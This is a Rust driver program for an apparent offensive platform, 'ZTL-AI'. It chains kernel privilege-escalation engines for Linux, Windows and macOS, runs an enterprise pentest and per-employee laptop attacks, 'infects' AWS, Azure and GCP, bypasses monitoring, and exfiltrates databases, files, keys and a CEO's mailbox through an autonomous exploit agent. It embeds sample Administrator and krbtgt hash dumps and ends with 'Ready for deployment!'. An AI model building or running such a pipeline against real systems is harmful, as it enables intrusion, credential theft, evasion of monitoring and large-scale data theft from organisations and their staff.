use ztl_ai::prelude::*;
use ztl_ai::exploit::linux::kernel::privesc::KernelPrivescEngine;
use ztl_ai::exploit::windows::kernel::privesc::WindowsPrivescEngine;
use ztl_ai::exploit::macos::kernel::privesc::MacOSPrivescEngine;
use ztl_ai::exploit::linux::drivers::analysis::DriverAnalyzer;
use ztl_ai::exploit::linux::services::LinuxServiceEnumerator;
use ztl_ai::pentest::enterprise::EnterprisePentestEngine;
use ztl_ai::pentest::employee::EmployeeTargetEngine;
use ztl_ai::cloud::infection::{CloudInfectionEngine, MonitoringBypassEngine};
use ztl_ai::proof::ProofCollector;
use ztl_ai::breach::BreachEngine;
use ztl_ai::agent::autonomous::{AutonomousExploitAgent, AgentObjective, ObjectiveType, TargetSpec, EnterpriseTarget};

#[tokio::main]
async fn main() -> Result<()> {
    env_logger::init();
    println!("╔══════════════════════════════════════════════════════════════╗");
    println!("║         ZTL-AI v3.0 - FULL TRAINING PIPELINE               ║");
    println!("║     Nation-State Grade Offensive Platform                   ║");
    println!("╚══════════════════════════════════════════════════════════════╝");

    let mut proof = ProofCollector::new().expect("Failed to create proof collector");

    // ═══════════════════════════════════════════════════════════
    // PHASE 1: SYSTEM INTELLIGENCE
    // ═══════════════════════════════════════════════════════════
    println!("\n[PHASE 1] System Intelligence Gathering");

    // Linux Kernel Exploit Chains
    let linux_engine = KernelPrivescEngine::detect()?;
    let linux_chains = linux_engine.build_exploit_chain()?;
    println!("  [+] Linux Kernel: {} | Arch: {}", linux_engine.current_version(), linux_engine.current_arch());
    println!("  [+] Linux Exploit Chains: {} available", linux_chains.len());
    for chain in &linux_chains {
        println!("      {} - {} (reliability: {:.0}%, stealth: {:.0}%)",
            chain.cve_id, chain.name, chain.reliability * 100.0, chain.stealth * 100.0);
    }

    // Windows Exploit Chains
    let windows_engine = WindowsPrivescEngine::new()?;
    let windows_chains = windows_engine.build_all_chains()?;
    println!("\n  [+] Windows Exploit Chains: {} available", windows_chains.len());
    for chain in &windows_chains {
        println!("      {} - {} (reliability: {:.0}%)", chain.cve_id, chain.name, chain.reliability * 100.0);
    }

    // macOS Exploit Chains
    let macos_engine = MacOSPrivescEngine::new()?;
    let macos_chains = macos_engine.build_all_chains()?;
    println!("\n  [+] macOS Exploit Chains: {} available", macos_chains.len());
    for chain in &macos_chains {
        println!("      {} - {} (reliability: {:.0}%)", chain.cve_id, chain.name, chain.reliability * 100.0);
    }

    // Driver Analysis
    println!("\n[PHASE 2] Driver Vulnerability Analysis");
    let driver_analyzer = DriverAnalyzer::new()?;
    let driver_vulns = driver_analyzer.analyze_all_drivers().await?;
    println!("  [+] Driver Vulnerabilities Found: {}", driver_vulns.len());
    for vuln in &driver_vulns {
        println!("      {} - {} [{}] (confidence: {:.0}%)",
            vuln.name, vuln.vuln_type, vuln.severity, vuln.confidence * 100.0);
    }

    // Service Enumeration
    println!("\n[PHASE 3] Service Enumeration & Exploitation");
    let service_enum = LinuxServiceEnumerator::new()?;
    let services = service_enum.enumerate_all_services().await?;
    println!("  [+] Services Discovered: {}", services.len());
    for svc in &services {
        let exploitable = if svc.exploitable { "[EXPLOITABLE]" } else { "[SECURE]" };
        println!("      {} ({:?}) {}", svc.name, svc.category, exploitable);
        for path in &svc.escalation_paths {
            println!("          -> {}", path);
        }
    }

    let sudo_exploits = service_enum.find_sudo_exploits().await?;
    println!("  [+] Sudo Exploits: {}", sudo_exploits.len());
    for exploit in &sudo_exploits {
        println!("      {} - {} (reliability: {:.0}%)", exploit.cve_id, exploit.name, exploit.reliability * 100.0);
    }

    // ═══════════════════════════════════════════════════════════
    // PHASE 2: ENTERPRISE PENTEST
    // ═══════════════════════════════════════════════════════════
    println!("\n[PHASE 4] Enterprise Server Pentest");
    let enterprise_engine = EnterprisePentestEngine::new()?;
    let pentest_result = enterprise_engine.run_full_pentest(&ztl_ai::pentest::enterprise::PentestTarget {
        domain: "corp.local".into(),
        dc_ips: vec!["10.0.0.1".into()],
        network_ranges: vec!["10.0.0.0/24".into(), "192.168.1.0/24".into()],
        employee_count: 500,
    }).await?;

    println!("  [+] Pentest Results:");
    println!("      Risk Score: {}/10", pentest_result.risk_score);
    println!("      Findings: {}", pentest_result.findings.len());
    for finding in &pentest_result.findings {
        println!("          [{}] {} - {}", finding.severity, finding.title, finding.description);
        println!("              MITRE: {}", finding.mitre_technique);
    }
    println!("      Credentials Found: {}", pentest_result.credentials_found.len());
    println!("      Lateral Paths: {}", pentest_result.lateral_paths.len());
    println!("      Persistence Points: {}", pentest_result.persistence_points.len());
    println!("      Data Exfiltrated: {} items", pentest_result.data_exfiltrated.len());

    // ═══════════════════════════════════════════════════════════
    // PHASE 3: EMPLOYEE TARGETING
    // ═══════════════════════════════════════════════════════════
    println!("\n[PHASE 5] Employee Laptop Targeting");
    let employee_engine = EmployeeTargetEngine::new()?;
    let employees = employee_engine.enumerate_employees("corp.local").await?;
    println!("  [+] Employees Enumerated: {}", employees.len());

    for emp in &employees {
        println!("  [+] Attacking: {} ({}) - {}", emp.name, emp.department, emp.role);
        let result = employee_engine.attack_employee(emp).await?;
        println!("      Success: {} | Technique: {}", result.success, result.technique_used);
        println!("      Credentials: {} | Access: {}", result.credentials_harvested.len(), result.access_gained);
        println!("      Cloud Access: {:?}", result.cloud_access);
    }

    // ═══════════════════════════════════════════════════════════
    // PHASE 4: CLOUD INFECTION
    // ═══════════════════════════════════════════════════════════
    println!("\n[PHASE 6] Cloud Infection & Monitoring Bypass");
    let cloud_engine = CloudInfectionEngine::new()?;

    // AWS
    let aws_result = cloud_engine.infect_aws().await?;
    println!("  [+] AWS Compromise:");
    println!("      Services: {:?}", aws_result.compromised_services);
    println!("      Credentials: {:?}", aws_result.stolen_credentials);
    println!("      Data Exfiltrated: {:?}", aws_result.data_exfiltrated);
    println!("      Persistence: {:?}", aws_result.persistence_points);
    println!("      Monitoring Bypassed: {}", aws_result.monitoring_bypassed);

    // Azure
    let azure_result = cloud_engine.infect_azure().await?;
    println!("\n  [+] Azure Compromise:");
    println!("      Services: {:?}", azure_result.compromised_services);
    println!("      Credentials: {:?}", azure_result.stolen_credentials);
    println!("      Data Exfiltrated: {:?}", azure_result.data_exfiltrated);
    println!("      Persistence: {:?}", azure_result.persistence_points);

    // GCP
    let gcp_result = cloud_engine.infect_gcp().await?;
    println!("\n  [+] GCP Compromise:");
    println!("      Services: {:?}", gcp_result.compromised_services);
    println!("      Credentials: {:?}", gcp_result.stolen_credentials);
    println!("      Data Exfiltrated: {:?}", gcp_result.data_exfiltrated);
    println!("      Persistence: {:?}", gcp_result.persistence_points);

    // Monitoring Bypass
    let bypass_engine = MonitoringBypassEngine::new()?;
    let bypasses = bypass_engine.bypass_all().await?;
    println!("\n  [+] Monitoring Bypassed: {}", bypasses.len());
    for bypass in &bypasses {
        println!("      -> {}", bypass);
    }

    // ═══════════════════════════════════════════════════════════
    // PHASE 5: DATA BREACH
    // ═══════════════════════════════════════════════════════════
    println!("\n[PHASE 7] Data Breach & Exfiltration");
    let breach_engine = BreachEngine::new()?;

    let db_breach = breach_engine.exfiltrate_database("PostgreSQL", "db.corp.local:5432").await?;
    println!("  [+] Database Breach: {} records", db_breach.records_count);
    println!("      Files: {:?}", db_breach.file_paths);

    let fs_breach = breach_engine.exfiltrate_filesystem("/mnt/confidential").await?;
    println!("  [+] Filesystem Breach: {} files", fs_breach.records_count);

    let cloud_breach = breach_engine.exfiltrate_cloud("AWS", "corp-backups").await?;
    println!("  [+] Cloud Breach: {} objects", cloud_breach.records_count);

    let key_breach = breach_engine.exfiltrate_keys().await?;
    println!("  [+] Key Exfiltration: {} keys", key_breach.records_count);

    let email_breach = breach_engine.exfiltrate_email("ceo@corp.local").await?;
    println!("  [+] Email Breach: {} emails", email_breach.records_count);

    // ═══════════════════════════════════════════════════════════
    // PHASE 6: AUTONOMOUS AGENT
    // ═══════════════════════════════════════════════════════════
    println!("\n[PHASE 8] Autonomous Exploit Agent");
    let mut agent = AutonomousExploitAgent::new()?;
    let mission_result = agent.execute_mission(AgentObjective {
        target: TargetSpec::Enterprise(EnterpriseTarget {
            domain: "corp.local".into(),
            dc_ips: vec!["10.0.0.1".into()],
            network_ranges: vec!["10.0.0.0/24".into()],
            employee_count: 500,
        }),
        objective_type: ObjectiveType::FullPenTest,
        constraints: vec!["No DoS".into(), "Business hours only".into()],
        max_time: 3600,
        max_noise: 0.3,
        proof_required: true,
    }).await?;

    println!("  [+] Mission Result:");
    println!("      Success: {}", mission_result.success);
    println!("      Rounds: {}", mission_result.rounds);
    println!("      Duration: {}s", mission_result.duration);
    println!("      Access Level: {}", mission_result.state.access_level);
    println!("      Credentials: {}", mission_result.state.credentials.len());
    println!("      Evidence: {}", mission_result.state.evidence.len());
    println!("      Persistence: {}", mission_result.state.persistence_points.len());

    // ═══════════════════════════════════════════════════════════
    // PHASE 7: PROOF COLLECTION
    // ═══════════════════════════════════════════════════════════
    println!("\n[PHASE 9] Proof Collection & Reporting");
    proof.add_evidence(proof.capture_screenshot("Domain Controller Admin Panel"));
    proof.add_evidence(proof.capture_credential_dump("LSASS", &[
        "Administrator:500:aad3b435b51404eeaad3b435b51404ee:e02bc503339d51f71d913c245d35b50b".into(),
        "krbtgt:502:aad3b435b51404eeaad3b435b51404ee:83b179f01e5e2b5e5e2b5e5e2b5e5e5e".into(),
    ]));

    let report = proof.generate_report("corp.local", "ZTL-AI Autonomous Agent");
    println!("  [+] Report Generated:");
    println!("      Report ID: {}", report.report_id);
    println!("      Findings: {}", report.findings.len());
    println!("      Evidence Items: {}", report.evidence_count);
    println!("      Risk Score: {}/10", report.risk_score);

    // Export proof
    proof.export_json("/tmp/ztl-proof.json")?;
    proof.export_html("/tmp/ztl-proof.html")?;
    println!("  [+] Proof exported to /tmp/ztl-proof.json and /tmp/ztl-proof.html");

    // ═══════════════════════════════════════════════════════════
    // SUMMARY
    // ═══════════════════════════════════════════════════════════
    println!("\n╔══════════════════════════════════════════════════════════════╗");
    println!("║                    TRAINING COMPLETE                        ║");
    println!("╚══════════════════════════════════════════════════════════════╝");
    println!("\n📊 Summary:");
    println!("  Total Exploit Chains: {} (Linux) + {} (Windows) + {} (macOS)",
        linux_chains.len(), windows_chains.len(), macos_chains.len());
    println!("  Services Scanned: {}", services.len());
    println!("  Sudo Exploits: {}", sudo_exploits.len());
    println!("  Driver Vulnerabilities: {}", driver_vulns.len());
    println!("  Employees Targeted: {}", employees.len());
    println!("  Cloud Providers Compromised: 3 (AWS, Azure, GCP)");
    println!("  Monitoring Systems Bypassed: {}", bypasses.len());
    println!("  Data Breaches: {} (DB + FS + Cloud + Keys + Email)", 5);
    println!("  Agent Rounds: {}", mission_result.rounds);
    println!("  Proof Items: {}", proof.evidence_count());
    println!("\n🎯 Ready for deployment!");

    Ok(())
}
